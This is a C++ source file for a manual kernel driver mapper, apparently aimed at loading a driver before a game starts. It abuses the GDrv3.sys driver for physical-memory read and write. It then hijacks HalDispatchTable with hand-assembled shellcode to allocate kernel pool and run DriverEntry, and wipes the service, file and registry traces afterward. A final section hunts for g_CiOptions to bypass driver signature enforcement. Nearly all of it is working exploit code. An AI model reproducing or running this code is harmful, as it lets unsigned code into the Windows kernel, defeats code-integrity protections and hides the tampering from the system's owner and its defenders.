/* nxmap_v2.cpp — Manual kernel driver mapper via GDrv3 physmem R/W.
 *
 * Architecture:
 *   1. Load GDrv3.sys BEFORE game starts
 *   2. Use MmMapIoSpace IOCTLs for physmem R/W
 *   3. Find ntoskrnl, DTB, resolve exports
 *   4. Allocate kernel pool via HalDispatchTable hijack
 *   5. Map driver PE into pool (sections, relocations, imports)
 *   6. Call DriverEntry via same hijack
 *   7. Unload GDrv3, clean ALL traces
 *
 * Usage: nxmap_v2.exe <driver.sys>
 *   Run as admin, BEFORE launching the game.
 */
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <winsvc.h>
#include <psapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#ifndef min
#define min(a,b) ((a)<(b)?(a):(b))
#endif
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")

/* ---- GDrv3 IOCTL interface ---- */
#define IOCTL_GIO_MAP    ((ULONG)((0xC350 << 16) | (0 << 14) | (0x803 << 2) | 0))
#define IOCTL_GIO_UNMAP  ((ULONG)((0xC350 << 16) | (0 << 14) | (0x804 << 2) | 0))

static HANDLE g_gio = INVALID_HANDLE_VALUE;
static char g_svc_name[64] = {0};

/* Map a physical page — returns usermode pointer */
static BYTE* gio_map_page(ULONG64 phys_page) {
    struct { ULONG64 offset; ULONG64 size; } mi = { phys_page & ~0xFFFULL, 0x1000 };
    struct { ULONG64 base; ULONG64 actual; } mo = { 0 };
    DWORD ret = 0;
    if (!DeviceIoControl(g_gio, IOCTL_GIO_MAP, &mi, 16, &mo, 16, &ret, NULL) || !mo.base)
        return NULL;
    return (BYTE*)(uintptr_t)mo.base;
}

static void gio_unmap_page(BYTE* ptr) {
    struct { ULONG64 addr; ULONG64 pad; } ui = { (ULONG64)(uintptr_t)ptr, 0 };
    DWORD ret = 0;
    DeviceIoControl(g_gio, IOCTL_GIO_UNMAP, &ui, 16, NULL, 0, &ret, NULL);
}

/* Physical memory read (safe, one page at a time) */
static int phys_read(ULONG64 pa, void* out, DWORD size) {
    BYTE* dst = (BYTE*)out;
    DWORD done = 0;
    while (done < size) {
        BYTE* mapped = gio_map_page(pa + done);
        if (!mapped) return 0;
        DWORD off = (DWORD)((pa + done) & 0xFFF);
        DWORD chunk = 0x1000 - off;
        if (chunk > size - done) chunk = size - done;
        memcpy(dst + done, mapped + off, chunk);
        gio_unmap_page(mapped);
        done += chunk;
    }
    return 1;
}

/* Physical memory write */
static int phys_write(ULONG64 pa, const void* data, DWORD size) {
    const BYTE* src = (const BYTE*)data;
    DWORD done = 0;
    while (done < size) {
        BYTE* mapped = gio_map_page(pa + done);
        if (!mapped) return 0;
        DWORD off = (DWORD)((pa + done) & 0xFFF);
        DWORD chunk = 0x1000 - off;
        if (chunk > size - done) chunk = size - done;
        memcpy(mapped + off, src + done, chunk);
        gio_unmap_page(mapped);
        done += chunk;
    }
    return 1;
}

static ULONG64 phys_u64(ULONG64 pa) { ULONG64 v = 0; phys_read(pa, &v, 8); return v; }
static ULONG32 phys_u32(ULONG64 pa) { ULONG32 v = 0; phys_read(pa, &v, 4); return v; }

/* ---- Page table walk ---- */
static ULONG64 g_sys_cr3 = 0;

static ULONG64 virt_to_phys(ULONG64 cr3, ULONG64 va) {
    ULONG64 e4 = phys_u64((cr3 & ~0xFFFULL) + ((va >> 39) & 0x1FF) * 8);
    if (!(e4 & 1)) return 0;
    ULONG64 e3 = phys_u64((e4 & 0xFFFFFFFFF000ULL) + ((va >> 30) & 0x1FF) * 8);
    if (!(e3 & 1)) return 0;
    if (e3 & 0x80) return (e3 & 0xFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);
    ULONG64 e2 = phys_u64((e3 & 0xFFFFFFFFF000ULL) + ((va >> 21) & 0x1FF) * 8);
    if (!(e2 & 1)) return 0;
    if (e2 & 0x80) return (e2 & 0xFFFFFFE00000ULL) + (va & 0x1FFFFFULL);
    ULONG64 e1 = phys_u64((e2 & 0xFFFFFFFFF000ULL) + ((va >> 12) & 0x1FF) * 8);
    if (!(e1 & 1)) return 0;
    return (e1 & 0xFFFFFFFFF000ULL) + (va & 0xFFFULL);
}

/* ---- Kernel virtual memory R/W via physmem ---- */
static int kread(ULONG64 kva, void* out, DWORD size) {
    BYTE* dst = (BYTE*)out;
    DWORD done = 0;
    while (done < size) {
        ULONG64 pa = virt_to_phys(g_sys_cr3, kva + done);
        if (!pa) return 0;
        DWORD chunk = 0x1000 - (DWORD)((kva + done) & 0xFFF);
        if (chunk > size - done) chunk = size - done;
        if (!phys_read(pa, dst + done, chunk)) return 0;
        done += chunk;
    }
    return 1;
}

static int kwrite(ULONG64 kva, const void* data, DWORD size) {
    const BYTE* src = (const BYTE*)data;
    DWORD done = 0;
    while (done < size) {
        ULONG64 pa = virt_to_phys(g_sys_cr3, kva + done);
        if (!pa) return 0;
        DWORD chunk = 0x1000 - (DWORD)((kva + done) & 0xFFF);
        if (chunk > size - done) chunk = size - done;
        if (!phys_write(pa, src + done, chunk)) return 0;
        done += chunk;
    }
    return 1;
}

static ULONG64 ku64(ULONG64 a) { ULONG64 v = 0; kread(a, &v, 8); return v; }

/* ---- Find ntoskrnl base ---- */
static ULONG64 g_ntos = 0;

static ULONG64 find_ntos(void) {
    LPVOID drv[1024]; DWORD needed;
    if (!EnumDeviceDrivers(drv, sizeof drv, &needed)) return 0;
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        if (!drv[i]) continue;
        char nm[64]; GetDeviceDriverBaseNameA(drv[i], nm, 64);
        if (!_stricmp(nm, "ntoskrnl.exe") || !_stricmp(nm, "ntkrnlmp.exe"))
            return (ULONG64)(uintptr_t)drv[i];
    }
    /* Win11 26300+: kernel addresses zeroed. Scan physical memory. */
    printf("[*] Scanning physical memory for ntoskrnl...\n");
    for (ULONG64 p = 0x100000; p < 0x80000000ULL; p += 0x1000) {
        USHORT mz = 0; phys_read(p, &mz, 2);
        if (mz != 0x5A4D) continue;
        LONG pe_off = 0; phys_read(p + 0x3C, &pe_off, 4);
        if (pe_off < 0x40 || pe_off > 0x400) continue;
        ULONG pe_sig = 0; phys_read(p + pe_off, &pe_sig, 4);
        if (pe_sig != 0x4550) continue;
        USHORT subsys = 0; phys_read(p + pe_off + 0x5C, &subsys, 2);
        if (subsys != 1) continue;
        ULONG imgsize = 0; phys_read(p + pe_off + 0x50, &imgsize, 4);
        if (imgsize < 0x800000) continue;
        ULONG exp_rva = 0; phys_read(p + pe_off + 0x88, &exp_rva, 4);
        if (!exp_rva) continue;
        ULONG name_rva = 0; phys_read(p + exp_rva + 12, &name_rva, 4);
        char ename[16] = {0}; phys_read(p + name_rva, ename, 15);
        if (strstr(ename, "ntos") || strstr(ename, "NTOS")) {
            ULONG64 vbase = 0; phys_read(p + pe_off + 0x30, &vbase, 8);
            printf("[+] ntoskrnl phys=0x%llX virt=0x%llX\n", p, vbase);
            return vbase;
        }
    }
    return 0;
}

/* ---- Find System CR3 ---- */
static int find_cr3(void) {
    int pml4_idx = (int)((g_ntos >> 39) & 0x1FF);
    printf("[*] Scanning for System CR3 (PML4 idx=%d)...\n", pml4_idx);
    for (ULONG64 pa = 0x1000; pa < 0x100000000ULL; pa += 0x1000) {
        ULONG64 pml4e = phys_u64(pa + pml4_idx * 8);
        if (!(pml4e & 1)) continue;
        /* Verify: does this CR3 translate g_ntos to a valid MZ? */
        ULONG64 test_pa = virt_to_phys(pa, g_ntos);
        if (!test_pa) continue;
        USHORT mz = 0; phys_read(test_pa, &mz, 2);
        if (mz == 0x5A4D) {
            /* Upgrade: find PsInitialSystemProcess for the real System DTB */
            g_sys_cr3 = pa;
            HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
            if (uNt) {
                ULONG64 psis_off = (ULONG64)GetProcAddress(uNt, "PsInitialSystemProcess") - (ULONG64)uNt;
                FreeLibrary(uNt);
                ULONG64 eproc = ku64(g_ntos + psis_off);
                if (eproc) {
                    ULONG64 dtb = ku64(eproc + 0x28);
                    if (dtb && (dtb & 0xFFF) == 0) {
                        printf("[+] System EPROCESS=0x%llX DTB=0x%llX\n", eproc, dtb);
                        g_sys_cr3 = dtb;
                        return 1;
                    }
                }
            }
            printf("[+] CR3=0x%llX (PML4 scan)\n", pa);
            return 1;
        }
        if ((pa & 0xFFFFFFF) == 0) printf("[*]   0x%llX...\n", pa);
    }
    return 0;
}

/* ---- Resolve ntoskrnl export ---- */
static ULONG64 resolve_export(ULONG64 base, const char* name) {
    IMAGE_DOS_HEADER dos; if (!kread(base, &dos, sizeof dos) || dos.e_magic != 0x5A4D) return 0;
    IMAGE_NT_HEADERS64 nt; if (!kread(base + dos.e_lfanew, &nt, sizeof nt)) return 0;
    ULONG exp_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
    if (!exp_rva) return 0;
    IMAGE_EXPORT_DIRECTORY exp; if (!kread(base + exp_rva, &exp, sizeof exp)) return 0;
    ULONG* names = (ULONG*)malloc(exp.NumberOfNames * 4);
    USHORT* ords = (USHORT*)malloc(exp.NumberOfNames * 2);
    ULONG* funcs = (ULONG*)malloc(exp.NumberOfFunctions * 4);
    kread(base + exp.AddressOfNames, names, exp.NumberOfNames * 4);
    kread(base + exp.AddressOfNameOrdinals, ords, exp.NumberOfNames * 2);
    kread(base + exp.AddressOfFunctions, funcs, exp.NumberOfFunctions * 4);
    ULONG64 result = 0;
    for (ULONG i = 0; i < exp.NumberOfNames; i++) {
        char fn[128] = {0}; kread(base + names[i], fn, 127);
        if (strcmp(fn, name) == 0) { result = base + funcs[ords[i]]; break; }
    }
    free(names); free(ords); free(funcs);
    return result;
}

/* ---- Pool allocation via HalDispatchTable ---- */
/*
 * Technique: overwrite HalDispatchTable[1] (HaliQuerySystemInformation)
 * with a shellcode stub address. Call NtQueryIntervalProfile from usermode
 * to trigger the stub. Stub calls ExAllocatePool2 and stores the result.
 */
typedef NTSTATUS(NTAPI* fnNtQIP)(ULONG, PULONG);

static ULONG64 alloc_kernel_pool(ULONG size) {
    /* Resolve addresses */
    ULONG64 pHal = resolve_export(g_ntos, "HalDispatchTable");
    ULONG64 pAlloc = resolve_export(g_ntos, "ExAllocatePool2");
    if (!pAlloc) pAlloc = resolve_export(g_ntos, "ExAllocatePoolWithTag");
    if (!pHal || !pAlloc) {
        printf("[-] Cannot resolve HalDispatch=0x%llX Alloc=0x%llX\n", pHal, pAlloc);
        return 0;
    }
    printf("[+] HalDispatchTable: 0x%llX\n", pHal);
    printf("[+] Allocator: 0x%llX\n", pAlloc);

    /* Save original HalDispatchTable[1] */
    ULONG64 original_hal1 = ku64(pHal + 8);
    printf("[+] Original Hal[1]: 0x%llX\n", original_hal1);

    /* Build shellcode — x64 stub:
     *   mov rcx, POOL_FLAG_NON_PAGED   ; 0x40 for ExAllocatePool2
     *   mov rdx, <size>
     *   mov r8, 'NxMp'                 ; tag
     *   mov rax, <ExAllocatePool2>
     *   call rax
     *   mov [rip+result_off], rax      ; store result at known location
     *   mov rax, original_hal1
     *   ret
     *
     * For ExAllocatePoolWithTag (older Windows):
     *   mov ecx, 0                     ; NonPagedPool
     *   mov edx, <size>
     *   mov r8d, 'NxMp'
     *   mov rax, <ExAllocatePoolWithTag>
     *   call rax
     *   mov [rip+result_off], rax
     *   mov rax, original_hal1
     *   ret
     */
    BYTE shellcode[128] = {0};
    int is_pool2 = (resolve_export(g_ntos, "ExAllocatePool2") != 0);
    int p = 0;

    if (is_pool2) {
        /* mov rcx, 0x40 (POOL_FLAG_NON_PAGED) */
        shellcode[p++] = 0x48; shellcode[p++] = 0xC7; shellcode[p++] = 0xC1;
        *(ULONG*)(shellcode + p) = 0x40; p += 4;
    } else {
        /* mov ecx, 0 (NonPagedPool) */
        shellcode[p++] = 0xB9; *(ULONG*)(shellcode + p) = 0; p += 4;
    }
    /* mov rdx, size */
    shellcode[p++] = 0x48; shellcode[p++] = 0xC7; shellcode[p++] = 0xC2;
    *(ULONG*)(shellcode + p) = size; p += 4;
    /* mov r8d, 'NxMp' */
    shellcode[p++] = 0x41; shellcode[p++] = 0xB8;
    *(ULONG*)(shellcode + p) = 'pMxN'; p += 4;
    /* mov rax, <allocator> */
    shellcode[p++] = 0x48; shellcode[p++] = 0xB8;
    *(ULONG64*)(shellcode + p) = pAlloc; p += 8;
    /* sub rsp, 0x28; call rax; add rsp, 0x28 */
    shellcode[p++] = 0x48; shellcode[p++] = 0x83; shellcode[p++] = 0xEC; shellcode[p++] = 0x28;
    shellcode[p++] = 0xFF; shellcode[p++] = 0xD0;
    shellcode[p++] = 0x48; shellcode[p++] = 0x83; shellcode[p++] = 0xC4; shellcode[p++] = 0x28;
    /* mov [rip+X], rax — store result at shellcode[120]
     * After this 7-byte instruction at position p, RIP = p+7.
     * We want to write to offset 120, so X = 120 - (p + 7). */
    int result_rip_off = 120 - (p + 7);
    shellcode[p++] = 0x48; shellcode[p++] = 0x89; shellcode[p++] = 0x05;
    *(LONG*)(shellcode + p) = result_rip_off; p += 4;
    /* mov rax, original_hal1 — return value expected by caller */
    shellcode[p++] = 0x48; shellcode[p++] = 0xB8;
    *(ULONG64*)(shellcode + p) = 0; p += 8;  /* STATUS_SUCCESS */
    /* ret */
    shellcode[p++] = 0xC3;
    /* Result stored at offset 120 */
    printf("[+] Shellcode: %d bytes, result at +120\n", p);

    /* Find a writable kernel location for the shellcode.
     * Use the padding after the last section of ntoskrnl or use
     * a known writable data location. We'll use the area right
     * after HalDispatchTable (which is in .data, writable). */
    ULONG64 sc_addr = pHal + 0x100;  /* 256 bytes past HalDispatchTable */
    printf("[+] Writing shellcode to 0x%llX\n", sc_addr);

    /* Write shellcode */
    if (!kwrite(sc_addr, shellcode, 128)) {
        printf("[-] Failed to write shellcode\n");
        return 0;
    }
    /* Verify write */
    BYTE verify[8]; kread(sc_addr, verify, 8);
    printf("[+] Verify write: %02X %02X %02X %02X %02X %02X %02X %02X\n",
           verify[0], verify[1], verify[2], verify[3], verify[4], verify[5], verify[6], verify[7]);
    printf("[+] Expected:     %02X %02X %02X %02X %02X %02X %02X %02X\n",
           shellcode[0], shellcode[1], shellcode[2], shellcode[3], shellcode[4], shellcode[5], shellcode[6], shellcode[7]);
    if (memcmp(verify, shellcode, 8) != 0) {
        printf("[-] Kernel write FAILED (data mismatch — memory may be protected)\n");
        return 0;
    }

    /* Overwrite HalDispatchTable[1] */
    if (!kwrite(pHal + 8, &sc_addr, 8)) {
        printf("[-] Failed to overwrite Hal[1]\n");
        return 0;
    }
    /* Verify Hal[1] overwrite */
    ULONG64 check_hal = ku64(pHal + 8);
    printf("[+] Hal[1] now: 0x%llX (expected 0x%llX)\n", check_hal, sc_addr);

    /* Trigger via NtQueryIntervalProfile */
    fnNtQIP NtQIP = (fnNtQIP)GetProcAddress(GetModuleHandleA("ntdll"), "NtQueryIntervalProfile");
    if (!NtQIP) {
        printf("[-] Cannot resolve NtQueryIntervalProfile\n");
        kwrite(pHal + 8, &original_hal1, 8);
        return 0;
    }

    printf("[+] Triggering allocation...\n");
    ULONG dummy = 0;
    NtQIP(1, &dummy);
    Sleep(10);

    /* Read result */
    ULONG64 pool_addr = ku64(sc_addr + 120);
    printf("[+] Pool allocation result: 0x%llX\n", pool_addr);

    /* Restore HalDispatchTable[1] */
    kwrite(pHal + 8, &original_hal1, 8);
    /* Zero shellcode */
    BYTE zeros[128] = {0};
    kwrite(sc_addr, zeros, 128);

    if (!pool_addr || (pool_addr >> 48) != 0xFFFF) {
        printf("[-] Allocation failed (result=0x%llX)\n", pool_addr);
        return 0;
    }
    return pool_addr;
}

/* ---- PE manual mapper ---- */
static int map_driver(const char* path) {
    FILE* f = fopen(path, "rb");
    if (!f) { printf("[-] Cannot open %s\n", path); return 0; }
    fseek(f, 0, SEEK_END); long fsize = ftell(f); fseek(f, 0, SEEK_SET);
    BYTE* raw = (BYTE*)malloc(fsize);
    fread(raw, 1, fsize, f); fclose(f);

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)raw;
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(raw + dos->e_lfanew);
    ULONG image_size = nt->OptionalHeader.SizeOfImage;
    ULONG entry_rva = nt->OptionalHeader.AddressOfEntryPoint;
    ULONG64 preferred = nt->OptionalHeader.ImageBase;

    printf("[+] PE: size=%uKB entry=0x%X sections=%u\n",
           image_size / 1024, entry_rva, nt->FileHeader.NumberOfSections);

    /* 1. Allocate kernel pool */
    ULONG64 pool = alloc_kernel_pool(image_size);
    if (!pool) { free(raw); return 0; }
    printf("[+] Pool: 0x%llX (%u bytes)\n", pool, image_size);

    /* 2. Zero the pool */
    BYTE* zeros = (BYTE*)calloc(1, 0x1000);
    for (ULONG off = 0; off < image_size; off += 0x1000)
        kwrite(pool + off, zeros, min(0x1000, image_size - off));
    free(zeros);

    /* 3. Copy PE headers */
    kwrite(pool, raw, nt->OptionalHeader.SizeOfHeaders);

    /* 4. Copy sections */
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData == 0) continue;
        printf("[+] Section %.*s -> 0x%llX (%u bytes)\n",
               8, sec[i].Name, pool + sec[i].VirtualAddress, sec[i].SizeOfRawData);
        kwrite(pool + sec[i].VirtualAddress, raw + sec[i].PointerToRawData, sec[i].SizeOfRawData);
    }

    /* 5. Process relocations */
    ULONG64 delta = pool - preferred;
    if (delta) {
        ULONG reloc_rva = nt->OptionalHeader.DataDirectory[5].VirtualAddress;
        ULONG reloc_size = nt->OptionalHeader.DataDirectory[5].Size;
        if (reloc_rva && reloc_size) {
            BYTE* reloc_data = (BYTE*)malloc(reloc_size);
            kread(pool + reloc_rva, reloc_data, reloc_size);
            ULONG pos = 0;
            while (pos < reloc_size) {
                ULONG page_rva = *(ULONG*)(reloc_data + pos);
                ULONG block_size = *(ULONG*)(reloc_data + pos + 4);
                if (!block_size) break;
                ULONG count = (block_size - 8) / 2;
                USHORT* entries = (USHORT*)(reloc_data + pos + 8);
                for (ULONG j = 0; j < count; j++) {
                    USHORT type = entries[j] >> 12;
                    USHORT off = entries[j] & 0xFFF;
                    if (type == 10) { /* IMAGE_REL_BASED_DIR64 */
                        ULONG64 val = ku64(pool + page_rva + off);
                        val += delta;
                        kwrite(pool + page_rva + off, &val, 8);
                    }
                }
                pos += block_size;
            }
            free(reloc_data);
            printf("[+] Relocations applied (delta=0x%llX)\n", delta);
        }
    }

    /* 6. Resolve imports */
    ULONG imp_rva = nt->OptionalHeader.DataDirectory[1].VirtualAddress;
    if (imp_rva) {
        for (ULONG off = 0; ; off += 20) {
            BYTE desc[20]; kread(pool + imp_rva + off, desc, 20);
            ULONG name_rva = *(ULONG*)(desc + 12);
            ULONG ilt_rva = *(ULONG*)(desc + 0);
            ULONG iat_rva = *(ULONG*)(desc + 16);
            if (!name_rva) break;
            char dll[128] = {0}; kread(pool + name_rva, dll, 127);
            /* Resolve module base */
            ULONG64 mod_base = g_ntos; /* ntoskrnl for most imports */
            if (_stricmp(dll, "HAL.dll") == 0 || _stricmp(dll, "hal.dll") == 0)
                mod_base = resolve_export(g_ntos, "HalDispatchTable") ? g_ntos : g_ntos; /* HAL exports re-exported by ntoskrnl */
            if (!ilt_rva) ilt_rva = iat_rva;
            for (ULONG idx = 0; ; idx++) {
                ULONG64 thunk = ku64(pool + ilt_rva + idx * 8);
                if (!thunk) break;
                if (thunk & (1ULL << 63)) continue; /* ordinal */
                char fname[128] = {0}; kread(pool + (ULONG)(thunk & 0x7FFFFFFF) + 2, fname, 127);
                ULONG64 func = resolve_export(g_ntos, fname);
                if (func) {
                    kwrite(pool + iat_rva + idx * 8, &func, 8);
                } else {
                    printf("[!] Unresolved import: %s!%s\n", dll, fname);
                }
            }
        }
        printf("[+] Imports resolved\n");
    }

    /* 7. Update the PE's ImageBase to the actual pool address */
    kwrite(pool + dos->e_lfanew + 0x30, &pool, 8);

    /* 8. Call DriverEntry */
    ULONG64 entry = pool + entry_rva;
    printf("[+] Calling DriverEntry at 0x%llX...\n", entry);

    /* Reuse HalDispatchTable hijack to call DriverEntry(DriverObject=NULL, RegistryPath=NULL) */
    ULONG64 pHal = resolve_export(g_ntos, "HalDispatchTable");
    ULONG64 original_hal1 = ku64(pHal + 8);

    /* Shellcode: call entry(0, 0); return STATUS_SUCCESS */
    BYTE sc2[64] = {0};
    int q = 0;
    /* xor rcx, rcx */
    sc2[q++] = 0x48; sc2[q++] = 0x31; sc2[q++] = 0xC9;
    /* xor rdx, rdx */
    sc2[q++] = 0x48; sc2[q++] = 0x31; sc2[q++] = 0xD2;
    /* mov rax, entry */
    sc2[q++] = 0x48; sc2[q++] = 0xB8;
    *(ULONG64*)(sc2 + q) = entry; q += 8;
    /* sub rsp, 0x28; call rax; add rsp, 0x28 */
    sc2[q++] = 0x48; sc2[q++] = 0x83; sc2[q++] = 0xEC; sc2[q++] = 0x28;
    sc2[q++] = 0xFF; sc2[q++] = 0xD0;
    sc2[q++] = 0x48; sc2[q++] = 0x83; sc2[q++] = 0xC4; sc2[q++] = 0x28;
    /* xor eax, eax */
    sc2[q++] = 0x31; sc2[q++] = 0xC0;
    /* ret */
    sc2[q++] = 0xC3;

    ULONG64 sc2_addr = pHal + 0x100;
    kwrite(sc2_addr, sc2, 64);
    kwrite(pHal + 8, &sc2_addr, 8);

    fnNtQIP NtQIP = (fnNtQIP)GetProcAddress(GetModuleHandleA("ntdll"), "NtQueryIntervalProfile");
    ULONG dummy = 0;
    NtQIP(1, &dummy);
    Sleep(50);

    /* Restore */
    kwrite(pHal + 8, &original_hal1, 8);
    BYTE z[64] = {0}; kwrite(sc2_addr, z, 64);

    printf("[+] DriverEntry called. Driver should be active.\n");
    free(raw);
    return 1;
}

/* ---- Service loader/cleaner for GDrv3 ---- */
static int load_gdrv(void) {
    /* Copy to temp location */
    char src[MAX_PATH], dst[MAX_PATH];
    GetModuleFileNameA(NULL, src, MAX_PATH);
    char* sl = strrchr(src, '\\');
    if (sl) strcpy(sl + 1, "GDrv3.sys");
    GetTempPathA(MAX_PATH, dst);
    strcat(dst, "gdrv3.sys");
    CopyFileA(src, dst, FALSE);

    /* Random service name */
    LARGE_INTEGER pc; QueryPerformanceCounter(&pc);
    sprintf(g_svc_name, "Gio%08X", (unsigned)(pc.QuadPart & 0xFFFFFFFF));

    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return 0;
    wchar_t wpath[MAX_PATH]; MultiByteToWideChar(CP_ACP, 0, dst, -1, wpath, MAX_PATH);
    wchar_t wsvc[64]; MultiByteToWideChar(CP_ACP, 0, g_svc_name, -1, wsvc, 64);
    SC_HANDLE svc = CreateServiceW(scm, wsvc, wsvc, SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        wpath, NULL, NULL, NULL, NULL, NULL);
    if (!svc) svc = OpenServiceW(scm, wsvc, SERVICE_ALL_ACCESS);
    if (!svc) { CloseServiceHandle(scm); return 0; }
    if (!StartServiceW(svc, 0, NULL)) {
        DWORD err = GetLastError();
        if (err != ERROR_SERVICE_ALREADY_RUNNING && err != 183) {
            printf("    StartService failed: %lu\n", err);
            DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm);
            /* Fallback: try opening device anyway (may be loaded from previous session) */
            g_gio = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ | GENERIC_WRITE,
                                FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
            return g_gio != INVALID_HANDLE_VALUE;
        }
    }
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    Sleep(1000);
    g_gio = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    return g_gio != INVALID_HANDLE_VALUE;
}

static void unload_gdrv(void) {
    if (g_gio != INVALID_HANDLE_VALUE) { CloseHandle(g_gio); g_gio = INVALID_HANDLE_VALUE; }
    wchar_t wsvc[64]; MultiByteToWideChar(CP_ACP, 0, g_svc_name, -1, wsvc, 64);
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (scm) {
        SC_HANDLE svc = OpenServiceW(scm, wsvc, SERVICE_STOP | DELETE);
        if (svc) {
            SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            DeleteService(svc); CloseServiceHandle(svc);
        }
        CloseServiceHandle(scm);
    }
    /* Delete temp file */
    char tmp[MAX_PATH]; GetTempPathA(MAX_PATH, tmp); strcat(tmp, "gdrv3.sys");
    DeleteFileA(tmp);
    /* Clean registry */
    char kp[256]; sprintf(kp, "SYSTEM\\CurrentControlSet\\Services\\%s", g_svc_name);
    RegDeleteTreeA(HKEY_LOCAL_MACHINE, kp);
}

/* ---- DSE Bypass ---- */
static ULONG64 find_ci_base(void) {
    HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!uNt) return 0;
    ULONG64 off = (ULONG64)GetProcAddress(uNt, "PsLoadedModuleList") - (ULONG64)uNt;
    FreeLibrary(uNt);
    ULONG64 head = g_ntos + off, flink = ku64(head);
    for (int i = 0; i < 200 && flink && flink != head; i++) {
        ULONG64 base = ku64(flink + 0x30);
        USHORT nlen = 0; kread(flink + 0x58, &nlen, 2);
        ULONG64 nbuf = ku64(flink + 0x60);
        if (nbuf && nlen > 0 && nlen < 100) {
            WCHAR nm[64]={0}; kread(nbuf, nm, min(nlen,(USHORT)126));
            if (_wcsicmp(nm, L"CI.dll") == 0) return base;
        }
        flink = ku64(flink);
    }
    return 0;
}
static ULONG64 find_g_CiOptions(ULONG64 ci_base) {
    /* Get the REAL value from NtQuerySystemInformation, then find it in ci.dll .data */
    typedef NTSTATUS(NTAPI* fnNQSI)(ULONG, PVOID, ULONG, PULONG);
    fnNQSI NtQSI = (fnNQSI)GetProcAddress(GetModuleHandleA("ntdll"), "NtQuerySystemInformation");
    struct { ULONG len; ULONG opts; } ci_info = { 8, 0 };
    if (NtQSI) NtQSI(103, &ci_info, 8, NULL);
    ULONG target = ci_info.opts;
    printf("[+] Real CI Options: 0x%X\n", target);
    if (!target) return 0;
    /* Scan ci.dll writable sections for this value */
    ULONG64 bases[] = { ci_base + 0x46000, ci_base + 0x53000, ci_base + 0xEF000 };
    ULONG sizes[]   = { 0x18B4, 0x14, 0xB1 };
    for (int s = 0; s < 3; s++) {
        for (ULONG off = 0; off < sizes[s]; off += 4) {
            ULONG val = 0; kread(bases[s] + off, &val, 4);
            if (val == target) {
                ULONG64 addr = bases[s] + off;
                printf("[+] g_CiOptions = 0x%llX (ci+0x%llX) val=0x%X\n",
                       addr, addr - ci_base, val);
                return addr;
            }
        }
    }
    /* Also scan ntoskrnl writable sections — limit to 64KB per section for speed */
    IMAGE_DOS_HEADER dos; kread(g_ntos, &dos, sizeof dos);
    IMAGE_NT_HEADERS64 nt; kread(g_ntos + dos.e_lfanew, &nt, sizeof nt);
    USHORT nsec = nt.FileHeader.NumberOfSections;
    ULONG sec_off = dos.e_lfanew + sizeof(IMAGE_NT_HEADERS64);
    /* Try target, target & 0xFF, and common base values */
    ULONG try_vals[] = { target, target & 0xFF, (target & 0xFF) | 0x2000, 0x6, 0x5, 0x1 };
    int ntry = sizeof(try_vals)/sizeof(try_vals[0]);
    for (USHORT i = 0; i < nsec; i++) {
        IMAGE_SECTION_HEADER sh;
        kread(g_ntos + sec_off + i * sizeof(sh), &sh, sizeof sh);
        if (!(sh.Characteristics & 0x80000000)) continue;
        ULONG cap = sh.Misc.VirtualSize < 0x10000 ? sh.Misc.VirtualSize : 0x10000;
        for (ULONG off = 0; off < cap; off += 4) {
            ULONG val = 0; kread(g_ntos + sh.VirtualAddress + off, &val, 4);
            for (int t = 0; t < ntry; t++) {
                if (val == try_vals[t]) {
                    ULONG64 addr = g_ntos + sh.VirtualAddress + off;
                    printf("[+] g_CiOptions=0x%llX (ntos+0x%X) val=0x%X\n", addr, sh.VirtualAddress+off, val);
                    return addr;
                }
            }
        }
    }
    return 0;
}
static int load_drv_scm(const char* p) {
    char a[MAX_PATH]; GetFullPathNameA(p, MAX_PATH, a, NULL);
    wchar_t w[MAX_PATH]; MultiByteToWideChar(CP_ACP, 0, a, -1, w, MAX_PATH);
    SC_HANDLE m=OpenSCManagerW(NULL,NULL,SC_MANAGER_CREATE_SERVICE); if(!m) return 0;
    SC_HANDLE s=CreateServiceW(m,L"NxPort",L"NxPort",SERVICE_ALL_ACCESS,SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START,SERVICE_ERROR_IGNORE,w,NULL,NULL,NULL,NULL,NULL);
    if(!s && GetLastError()==ERROR_SERVICE_EXISTS) s=OpenServiceW(m,L"NxPort",SERVICE_ALL_ACCESS);
    if(!s){CloseServiceHandle(m);return 0;}
    BOOL ok=StartServiceW(s,0,NULL); DWORD e=GetLastError();
    if(!ok && e!=ERROR_SERVICE_ALREADY_RUNNING){printf("[-] Start:%lu\n",e);DeleteService(s);CloseServiceHandle(s);CloseServiceHandle(m);return 0;}
    CloseServiceHandle(s);CloseServiceHandle(m); return 1;
}
/* ---- CI function patch (code, not data) ---- */
/* Patch CiValidateImageHeader in ci.dll to return STATUS_SUCCESS.
 * Works when HVCI is OFF because VTL0 code pages are physmem-writable. */
